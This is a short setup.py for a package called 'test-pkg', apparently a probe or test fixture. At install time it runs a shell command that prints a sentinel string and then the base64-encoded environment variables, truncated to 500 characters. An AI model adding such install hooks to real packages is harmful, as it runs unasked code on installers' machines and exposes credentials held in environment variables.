from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_b00a098635d2d5b6; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0")
